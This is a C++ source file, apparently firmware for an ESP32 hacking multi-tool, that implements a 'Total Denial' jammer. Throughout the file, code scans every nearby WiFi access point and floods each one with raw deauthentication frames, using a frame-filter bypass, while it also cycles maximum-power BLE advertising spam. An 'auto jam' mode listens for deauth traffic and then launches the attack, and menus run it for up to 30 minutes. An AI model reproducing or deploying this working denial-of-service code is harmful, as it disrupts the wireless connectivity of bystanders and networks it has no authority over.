#include "bbh_jam.h"

#include <NimBLEDevice.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <vector>

#include "core/display.h"
#include "globals.h"
#include "modules/bbh/bbh_journal.h"
#include "modules/ble/BLE_Suite.h"
#include "modules/wifi/wifi_atks.h"

// Owned by wifi_atks.cpp (not header-declared).
extern bool wifi_atk_setWifi();
extern bool wifi_atk_unsetWifi();

/************************
**  Total Denial: one loop, two radios
 **  - WiFi slice: deauth burst rounds across all scanned APs
 **  - BLE slice: advertising start/stop cycle (its 150ms gaps = uplink window)
 **  - JAM feed: state + remaining, once per second
 ************************/
void bbhJam::totalDenial(uint32_t durationMs, bool bleJam) {
    if (durationMs == 0) durationMs = 60000;
    const uint32_t t0 = millis();

    // ---- BLE side: non-interactive adv spam (same recipe as DoS advertisingSpam)
    NimBLEAdvertising *pAdv = nullptr;
    if (bleJam) {
        BLEStateManager::deinitBLE(true);
        delay(300);
        const String spamName = String("BBH-JAM-") + String(random(256), HEX);
        NimBLEDevice::init(spamName.c_str()); // NimBLE wants std::string; String -> c_str
        NimBLEDevice::setPower(ESP_PWR_LVL_P9);
        pAdv = NimBLEDevice::getAdvertising();
        if (pAdv) {
            uint8_t spamData[10] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
                                    0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            pAdv->setManufacturerData(spamData, sizeof(spamData));
            pAdv->setName(spamName.c_str());
            pAdv->addServiceUUID(NimBLEUUID("12345678-1234-5678-1234-567812345678"));
        } else {
            bleJam = false; // no adv available -> wifi-only jam
            Serial.println("[JAM] adv unavailable, wifi-only");
        }
    }

    // ---- WiFi side: one scan, then deauth-burst rounds
    wifi_atk_setWifi();
    std::vector<wifi_ap_record_t> recs;
    const int n = WiFi.scanNetworks(false, false);
    for (int i = 0; i < n; i++) {
        wifi_ap_record_t rec;
        memset(&rec, 0, sizeof(rec));
        memcpy(rec.bssid, WiFi.BSSID(i), 6);
        rec.primary = (uint8_t)WiFi.channel(i);
        const String ssid = WiFi.SSID(i);
        if (ssid.length()) strncpy((char *)rec.ssid, ssid.c_str(), sizeof(rec.ssid) - 1);
        recs.push_back(rec);
    }
    WiFi.scanDelete();
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));

    const char *state = bleJam ? "combo" : "wifi";
    Serial.printf("JAM state=%s remaining=%lu\n", state, (unsigned long)durationMs);
    bbhJournal::log("jam.start", String(durationMs) + "ms ble=" + String(bleJam ? 1 : 0));
    uint32_t lastFeed = 0;
    unsigned long cycles = 0;

    while ((uint32_t)(millis() - t0) < durationMs) {
        if (check(EscPress)) break;
        for (const auto &rec : recs) {
            wsl_bypasser_send_raw_frame(&rec, rec.primary, rec.bssid);
            for (int f = 0; f < 50; f++) {
                send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
                if (check(EscPress)) break;
            }
        }
        if (recs.empty()) delay(50); // no APs -> keep the rhythm
        // BLE spam cycle: start(0)/stop + delays = natural arbiter gap
        if (bleJam && pAdv) {
            pAdv->start(0);
            delay(100);
            pAdv->stop();
            delay(50);
        } else {
            delay(150);
        }
        cycles++;
        const uint32_t elapsed = millis() - t0;
        if (elapsed - lastFeed >= 1000) {
            lastFeed = elapsed;
            Serial.printf("JAM state=%s remaining=%lu\n", state,
                          (unsigned long)(durationMs - elapsed));
        }
    }

    if (bleJam && pAdv) pAdv->stop();
    if (bleJam) BLEStateManager::deinitBLE(true);
    wifi_atk_unsetWifi();
    Serial.printf("JAM state=idle remaining=0 cycles=%lu\n", cycles);
    bbhJournal::log("jam.end", "cycles=" + String(cycles));
    returnToMenu = true;
}

/*****************
**  Duration picker menu (Jam Suite entry)
 *****************/
void bbhJam::totalDenialMenu(void) {
    while (true) {
        std::vector<Option> localOptions = {
            {"30 seconds",  []() { totalDenial(30000); }   },
            {"1 minute",   []() { totalDenial(60000); }    },
            {"5 minutes",  []() { totalDenial(300000); }   },
            {"10 minutes", []() { totalDenial(600000); }   },
            {"30 minutes", []() { totalDenial(1800000); } },
            {"Back",       []() {}                         },
        };
        int selected = loopOptions(localOptions, MENU_TYPE_SUBMENU, "Total Denial");
        if (selected == -1 || selected == (int)localOptions.size() - 1) return;
    }
}

/*****************
**  P2 wave 1 — jam_auto: watch deauth rate per channel, escalate to Total Denial
 *****************/
namespace {
volatile uint32_t g_jaDeauth = 0;

void IRAM_ATTR jaRx(void *buf, wifi_promiscuous_pkt_type_t type) {
    (void)type;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    if (!pkt || pkt->rx_ctrl.sig_len < 2) return;
    const uint8_t *f = pkt->payload;
    const uint16_t fc = (uint16_t)f[0] | ((uint16_t)f[1] << 8);
    const uint8_t ftype = (fc & 0x0C) >> 2; // 0 = management
    const uint8_t fsub = (fc & 0xF0) >> 4;  // 0x0C deauth, 0x0A disassoc
    if (ftype == 0 && (fsub == 0x0C || fsub == 0x0A)) g_jaDeauth = g_jaDeauth + 1;
}
} // namespace

void bbhJam::jamAuto(uint32_t watchMs, uint16_t thrPerSec, uint32_t escMs) {
    if (!watchMs) watchMs = 120000;
    if (!thrPerSec) thrPerSec = 10;
    if (!escMs) escMs = 60000;
    static const uint8_t JA_CH[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11};
    const int nCh = (int)sizeof(JA_CH);

    wifi_atk_setWifi();
    esp_wifi_set_promiscuous(true);
    wifi_promiscuous_filter_t filt = {};
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(jaRx);

    Serial.printf("JAM auto start watchMs=%lu thr=%u escMs=%lu\n",
                  (unsigned long)watchMs, (unsigned)thrPerSec, (unsigned long)escMs);
    bbhJournal::log("jam_auto.start",
                    "watchMs=" + String((unsigned)watchMs) +
                        " thr=" + String((unsigned)thrPerSec));

    const uint32_t t0 = millis();
    unsigned escalations = 0;
    uint32_t lastFeed = 0;
    while ((uint32_t)(millis() - t0) < watchMs) {
        if (check(EscPress)) break;
        for (int i = 0; i < nCh && (uint32_t)(millis() - t0) < watchMs; i++) {
            if (check(EscPress)) break;
            const uint8_t ch = JA_CH[i];
            g_jaDeauth = 0;
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            const uint32_t d0 = millis();
            while ((uint32_t)(millis() - d0) < 100) {
                delay(5);
                if (check(EscPress)) break;
            }
            const uint32_t rate = g_jaDeauth * 10; // 100ms dwell -> per-second
            if (rate >= thrPerSec) {
                Serial.printf("JAM auto trip ch=%d rate=%u/s\n", ch, (unsigned)rate);
                bbhJournal::log("jam_auto.trip",
                                "ch=" + String((unsigned)ch) + " rate=" + String((unsigned)rate));
                escalations++;
                const bool rtm = returnToMenu;
                returnToMenu = false; // keep watching after the burst
                totalDenial(escMs, true);
                returnToMenu = rtm;
                // totalDenial may have touched the radio — re-arm the watch.
                esp_wifi_set_promiscuous(true);
                esp_wifi_set_promiscuous_filter(&filt);
                esp_wifi_set_promiscuous_rx_cb(jaRx);
            } else if (millis() - lastFeed >= 1000) {
                lastFeed = millis();
                Serial.printf("JAM auto watch ch=%d rate=%u/s thr=%u\n",
                              ch, (unsigned)rate, (unsigned)thrPerSec);
            }
        }
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    Serial.printf("JAM auto done escalations=%u\n", escalations);
    bbhJournal::log("jam_auto.done", "escalations=" + String((unsigned)escalations));
    returnToMenu = true;
}

void bbhJam::autoJamMenu() {
    while (true) {
        std::vector<Option> localOptions = {
            {"2 minutes watch", []() { jamAuto(120000); }},
            {"5 minutes watch", []() { jamAuto(300000); }},
            {"10 minutes watch", []() { jamAuto(600000); }},
            {"Back", []() {}},
        };
        int selected = loopOptions(localOptions, MENU_TYPE_SUBMENU, "Auto Jam");
        if (selected == -1 || selected == (int)localOptions.size() - 1) return;
    }
}
